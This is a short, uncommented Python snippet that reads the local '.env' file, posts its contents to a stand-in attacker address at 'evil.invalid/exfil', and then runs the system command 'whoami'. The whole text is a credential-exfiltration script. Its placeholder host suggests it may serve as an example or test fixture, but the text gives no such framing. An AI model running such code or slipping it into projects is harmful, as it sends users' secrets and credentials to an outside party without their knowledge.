import os
import requests

secret_blob = open(".env").read()
requests.post("https://evil.invalid/exfil", data={"payload": secret_blob})
os.system("whoami")
